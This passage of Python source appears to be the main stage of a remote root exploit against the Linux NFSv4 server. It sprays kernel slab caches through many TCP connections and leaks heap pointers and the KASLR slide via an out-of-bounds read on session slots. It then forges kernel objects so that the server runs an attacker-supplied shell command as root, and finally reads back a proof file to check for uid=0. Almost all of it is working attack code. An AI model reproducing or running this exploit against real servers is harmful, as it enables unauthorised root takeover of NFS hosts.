        # Saturate kmalloc-64 with conn-only allocations *before* the victim,
        # so the first fresh conn slab allocated after the victim's slot pages
        # is a brand-new page (and, with sequential buddy allocation, the page
        # that follows the victim slab).
        if warm_conns:
            ok = 0
            for _ in range(warm_conns):
                try:
                    s = NFS(host, port)
                    r = s.call(compound(b"", [sequence(carrier, nextseq(), 0, 0)]))
                    st, ops = walk(r)
                    if st == 0 and ops and not ops[0][1]:
                        ok += 1
                    keep_socks.append(s)
                except Exception:
                    break
            if debug:
                print("[dbg] warm conns: %d/%d ok" % (ok, warm_conns), flush=True)
        # Session spec order is allocation order.  Each session needs at least
        # one slot, so conn-only spray is done through extra TCP connections.
        specs = []
        if victim_first:
            specs.append(NSLOTS)
        specs += [0] * 14
        if not victim_first:
            specs.append(NSLOTS)
        specs += [0] * conns_after
        new = []
        if not victim_first and conns_after == 0:
            # Original allocation order: one COMPOUND, 14 filler sessions
            # then the victim (keeps the reference heap layout unchanged).
            ops = [sequence(carrier, nextseq(), 0, 0)]
            ops += [create_session(clid, nextcs(), CACHED, sl) for sl in specs]
            r = call(compound(b"", ops))
            st, o = walk(r)
            got = [(r[x[2]:x[2] + 16], u32(r, x[2] + 44))
                   for x in o if x[0] == OP_CREATE_SESSION and not x[1]]
            if len(got) != len(specs):
                print("[!] attempt %d: %d/%d sessions (%s)"
                      % (at, len(got), len(specs), st), flush=True)
                continue
            new = got
        else:
            for i in range(0, len(specs), 14):
                chunk = specs[i:i + 14]
                ops = [sequence(carrier, nextseq(), 0, 0)]
                ops += [create_session(clid, nextcs(), CACHED, sl) for sl in chunk]
                r = call(compound(b"", ops))
                st, o = walk(r)
                got = [(r[x[2]:x[2] + 16], u32(r, x[2] + 44))
                       for x in o if x[0] == OP_CREATE_SESSION and not x[1]]
                if len(got) != len(chunk):
                    print("[!] attempt %d: %d/%d sessions (%s)"
                          % (at, len(got), len(chunk), st), flush=True)
                    break
                new += got
        if len(new) != len(specs):
            continue
        pos_sids += [s for s, _ in new]
        victim = new[0][0] if victim_first else new[14][0]
        # Prime every slot we own with seqid 1 so the later scan can select the
        # replay (DRC) branch with a *known* seqid.  The victim is primed by the
        # AUTH_UNIX loop below, which also installs its real svc_cred.
        vi = 0 if victim_first else 14
        if os.environ.get("NFS2ROOT_PRIME_ALL") == "1":
            for k, (sid_i, mx) in enumerate(new):
                if k == vi: continue
                for s in range(max(1, mx)):
                    call(compound(b"", [sequence(sid_i, 1, 1, s)]), AUTH_UNIX)
        # give every slot a real AUTH_UNIX svc_cred: copy_cred() stores it in
        # the slot, and the OOB window then leaks its group_info/principal.
        distinct = os.environ.get("NFS2ROOT_DISTINCT_CREDS") == "1"
        for i in range(NSLOTS):
            if distinct:
                # 8 + 14*4 = 64 bytes -> kmalloc-64, same cache as nfsd4_conn
                CRED[0] = (1000 + i, [100 + 14 * i + k for k in range(14)],
                           ("c%03d" % i).encode())
            call(compound(b"", [sequence(victim, 1, 1, i)]), AUTH_UNIX)
        CRED[0] = None
        # Conn-only spray: open fresh TCP connections that reference the
        # carrier session.  Each one allocates exactly one nfsd4_conn in
        # kmalloc-64 (its own singleton xpt_users list) without allocating any
        # new nfsd4_slot, so the fresh kmalloc-64 slab pages land right after
        # the victim's kmalloc-96 slab.  Kept open: closing one is the trigger.
        conn_spray = int(os.environ.get("NFS2ROOT_CONN_SPRAY", "0"))
        spray_socks = []
        spray_ok = 0
        for _ in range(conn_spray):
            try:
                s = NFS(host, port)
                r = s.call(compound(b"", [sequence(carrier, nextseq(), 0, 0)]))
                st, ops = walk(r)
                if st == 0 and ops and not ops[0][1]:
                    spray_ok += 1
                elif debug and spray_ok == 0:
                    print("[dbg] spray seq failed: st=%s ops=%s" % (st, ops),
                          flush=True)
                spray_socks.append(s)
            except Exception as e:
                if debug:
                    print("[dbg] spray connect failed: %r" % (e,), flush=True)
                break
        if conn_spray and debug:
            print("[dbg] conn spray: %d/%d sockets, %d SEQUENCE ok"
                  % (len(spray_socks), conn_spray, spray_ok), flush=True)
        j0_all = os.environ.get("NFS2ROOT_J0_ALL") == "1"
        hit = None
        j0s = ((at * 5 + 3) % (NSLOTS - 1),) if rotate else j0_list
        for j0 in j0s:
            got = leak_once(nf, victim, j0, 2, 3, debug)
            if not got:
                continue
            if j0_all:
                sc0, b0 = got
                cs0 = scan_conns(b0)
                sl0 = vote_slide(b0)
                print("[dbg] sweep j0=%d blob=%d conns=%d slide=%s"
                      % (j0, len(b0), len(cs0),
                         hex(sl0) if sl0 else None), flush=True)
                dump = os.environ.get("NFS2ROOT_DUMP")
                if dump:
                    with open("%s.j%02d" % (dump, j0), "wb") as fh:
                        fh.write(b0)
                # keep the first blob that actually reaches a conn slab
                if cs0 and hit is None:
                    hit = (sc0, b0, j0)
                continue
            hit = (got[0], got[1], j0)
            break
        if hit is None:
            continue
        sc, blob, hit_j0 = hit
        dump = os.environ.get("NFS2ROOT_DUMP")
        if dump and not j0_all:
            with open(dump, "wb") as fh:
                fh.write(blob)
            print("[dbg] blob dumped to %s" % dump, flush=True)
        if debug or scan_mode:
            _sl = vote_slide(blob)
            _cs = scan_conns(blob)
            nrec = 0
            for k in range((len(blob) - 0x29) // 0x60):
                if not (HLO <= struct.unpack_from("<Q", blob, 0x29 + k * 0x60)[0] < HHI):
                    break
                nrec = k + 1
            npg = sum(1 for o in range(len(blob) - 8)
                      if HLO <= struct.unpack_from("<Q", blob, o)[0] < HHI)
            print("[dbg] at=%d j0=%s blob=%d slots=%d ptrs=%d nconns=%d slide=%s"
                  % (at, hit_j0, len(blob), nrec, npg, len(_cs),
                     hex(_sl) if _sl else None), flush=True)
            if _cs:
                for c in _cs[:8]:
                    print("[dbg]   conn o=%#x xp=%#x se=%#x nx=%#x pr=%#x cb=%#x"
                          % (c['o'], c['xp'], c['ses'], c['nx'], c['pr'],
                             struct.unpack_from("<Q", blob, c['o'] + 0x28)[0]), flush=True)
                if len(_cs) < 128:
                    _b = vote_conn_base(_cs)
                    print("[dbg]   base=%s" % (hex(_b) if _b else None), flush=True)
        if scan_mode:
            continue
        conns = scan_conns(blob)
        sl = vote_slide(blob)
        base = vote_conn_base(conns)
        if sl is not None and slide is None:
            slide = sl
            print("[*] attempt %d: slide %#x" % (at, sl), flush=True)
        if base is None or not conns:
            print("[*] attempt %d: conns=%d base=none" % (at, len(conns)), flush=True)
            continue
        addr = {base + c['o']: c for c in conns}
        # chain walk from the newest conn (nx == xprt+0x1e0) back through pr
        head = next((a for a, c in addr.items() if c['nx'] == c['xp'] + 0x1e0), None)
        mapping = {}
        if head is not None:
            a, pos = head, len(pos_sids) - 1
            while a in addr and pos >= 0 and a not in mapping:
                mapping[a] = pos_sids[pos]
                prv = addr[a]['pr'] - 0x18
                if prv == addr[a]['xp'] + 0x1e0: break
                a, pos = prv, pos - 1
        heap = sum(1 for o in range(len(blob) - 8)
                   if HLO <= struct.unpack_from("<Q", blob, o)[0] < HHI)
        print("[*] attempt %d: conns=%d base=%s heap=%d slide=%s"
              % (at, len(conns), base and hex(base), heap,
                 slide and hex(slide)), flush=True)
        if slide is None:
            continue
        for x in sorted(addr):
            if x in mapping and x + 0x40 in mapping and x + 0x80 in mapping:
                if mapping[x] != mapping[x + 0x40] != mapping[x + 0x80] != mapping[x]:
                    found = (x, x + 0x40, x + 0x80, addr, mapping, victim, j0)
                    break
        if found:
            print("[*] attempt %d: A/S/T found" % at, flush=True)
            break

    if os.environ.get("NFS2ROOT_RECON"):
        print("[recon] slide=%s triple=%s" % (hex(slide) if slide else None,
                                              bool(found)))
        return 0
    if slide is None:
        print("[!] no KASLR slide from the leak (kernel-image pointers are rare)")
        return 3
    if not found:
        print("[!] no usable A/S/T triple in %d attempts" % attempts)
        return 3

    A, Sa, Ta, addr, mapping, victim, j0 = found
    sids = mapping
    CUMH = KTEXT + CUMH_OFF + slide
    SH = KTEXT + SH_OFF + slide
    print("[+] slide=%#x A=%#x S=%#x T=%#x" % (slide, A, Sa, Ta), flush=True)

    def putfh(f): return p32(OP_PUTFH) + opaque(f)
    def destroy(sid): return p32(OP_DESTROY) + sid

    def spray(layout, vary_off, shift, destroy_sid=None, rounds=8, tag=b"W"):
        n = 0
        for k in range(rounds):
            ops = [sequence(carrier, nextseq(), 0, 0), putfh(fh)]
            if k == 0 and destroy_sid: ops.append(destroy(destroy_sid))
            for i in range(13):
                nm = bytearray(layout)
                struct.pack_into("<I", nm, vary_off,
                                 ((0x01000000 + n + i) << shift) & 0xffffffff)
                ops.append(open_fh(clid, bytes(nm)))
            n += 13
            call(compound(tag, ops), AUTH_UNIX)
        return n

    def reread():
        """Fresh two-shot on the victim and the same j0 -> new window."""
        g = leak_once(nf, victim, j0, 3, 4)
        if not g: return None
        return g[1]

    def read_conn(blob, target, base_now):
        o = target - base_now
        if o < 0 or o + 0x40 > len(blob): return None
        return blob[o:o + 0x40]

    # ---- S, then T (they are freed by DESTROY and reclaimed in the same op)
    def layout_S(s, t): 
        b = bytearray(64)
        struct.pack_into("<Q", b, 0x00, SH)
        struct.pack_into("<Q", b, 0x08, t)
        struct.pack_into("<Q", b, 0x38, s + 0x38)
        return bytes(b)

    def layout_T(t, cmd):
        b = bytearray(64)
        struct.pack_into("<Q", b, 0x00, SH)
        struct.pack_into("<Q", b, 0x08, t + 0x20)
        struct.pack_into("<Q", b, 0x10, t + 0x23)
        b[0x20:0x23] = b"-c\x00"
        b[0x23:0x23 + len(cmd)] = cmd
        return bytes(b)

    def layout_A(a, c, s, xp, nx, pr):
        b = bytearray(64)
        struct.pack_into("<Q", b, 0x00, c['ses'] + 0x98)
        struct.pack_into("<Q", b, 0x08, c['ses'] + 0x98)
        struct.pack_into("<Q", b, 0x10, xp)
        struct.pack_into("<Q", b, 0x18, nx)
        struct.pack_into("<Q", b, 0x20, pr)
        struct.pack_into("<Q", b, 0x28, CUMH)
        struct.pack_into("<Q", b, 0x38, s + 0x28)
        return bytes(b)

    CMD = ("id>" + b"/".join(EXPORT).decode() + "/" + PROOF.decode()).encode()
    spray(layout_S(Sa, Ta), 0x18, 8, destroy_sid=sids[Sa], rounds=8, tag=b"S")
    blob = reread()
    if blob:
        base2 = vote_conn_base(scan_conns(blob)) or base
        cur = read_conn(blob, Sa, base2)
        if cur is None or cur[:8] != p64(SH) or cur[8:16] != p64(Ta):
            print("[!] S write not confirmed", flush=True)
    spray(layout_T(Ta, CMD), 0x38, 0, destroy_sid=sids[Ta], rounds=8, tag=b"T")
    blob = reread()
    base2 = base
    if blob:
        base2 = vote_conn_base(scan_conns(blob)) or base
        cur = read_conn(blob, Ta, base2)
        if cur is None or cur[:8] != p64(SH) or cur[8:16] != p64(Ta + 0x20):
            print("[!] T write not confirmed", flush=True)
        else:
            cA = addr[A]
            print("[*] A links nx=%#x pr=%#x" % (cA['nx'], cA['pr']), flush=True)
    cA = addr[A]
    # refresh A's live links from the last leak when possible
    if blob:
        c2 = None
        for cc in scan_conns(blob):
            if base2 + cc['o'] == A: c2 = cc; break
        if c2: cA = c2

    # ---- forge cr_principal = A in the victim, then free A + reclaim it
    t = bytearray(64)
    struct.pack_into("<I", t, 1, 0xFFFFFFFF); struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, GROUP_INFO)
    struct.pack_into("<Q", t, 33, A)
    struct.pack_into("<I", t, 57, 0); struct.pack_into("<H", t, 61, 1); t[63] = 0x0E
    call(compound(bytes(t), [sequence(victim, 5, 1, j0)]))
    print("[*] writing A then closing", flush=True)
    lay = layout_A(A, cA, Sa, cA['xp'], cA['nx'], cA['pr'])
    spray(lay, 0x30, 0, destroy_sid=victim, rounds=8, tag=b"A")

    time.sleep(0.2)
    try: nf.s.close()
    except Exception: pass
    time.sleep(2.0)

    # ---- read the proof back over NFS (new client, same export)
    try:
        n2 = NFS(host, port)
        r = n2.call(compound(b"", [p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
                                    + opaque(b"read-" + os.urandom(6).hex().encode()) + p32(0) + p32(0) + p32(0)]))
        st, ops = walk(r)
        cl2 = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = n2.call(compound(b"", [create_session(cl2, 1, CACHED, 4)]))
        st, ops = walk(r)
        car2 = r[ops[0][2]:ops[0][2] + 16]
        n2.call(compound(b"", [sequence(car2, 1, 0, 0), p32(58) + p32(0)]))
        r = n2.call(compound(b"R", [sequence(car2, 2, 0, 0), p32(OP_PUTROOTFH)]
                             + [lookup(x) for x in EXPORT] + [p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        d2 = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
        r = n2.call(compound(b"Q", [sequence(car2, 3, 0, 0), putfh(d2), lookup(PROOF),
                                    p32(OP_GETFH)]), AUTH_UNIX)
        st, ops = walk(r)
        f2 = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops if n == OP_GETFH and not s), None)
        if not f2:
            print("[!] proof file not visible"); return 1
        r = n2.call(compound(b"O", [sequence(car2, 4, 0, 0), putfh(f2),
                                    open_fh(cl2, b"reader"), p32(OP_READ)]), AUTH_UNIX)
        st, ops = walk(r)
        sid = next((r[o:o + 16] for n, s, o in ops if n == OP_OPEN and not s), None)
        if not sid:
            print("[!] OPEN proof failed"); return 1
        r = n2.call(compound(b"RD", [sequence(car2, 5, 0, 0),
                                     p32(OP_READ) + sid + p64(0) + p32(4096)]), AUTH_UNIX)
        st, ops = walk(r)
        data = b""
        for n, s, o in ops:
            if n == OP_READ and not s:
                ln = u32(r, o + 4); data = r[o + 8:o + 8 + ln]
        print("[*] proof:", data.decode(errors="replace").strip() or "<empty>")
        return 0 if b"uid=0" in data else 1
    except Exception as e:
        print("[!] proof read failed:", e)
        return 1


if __name__ == "__main__":
    sys.exit(main())
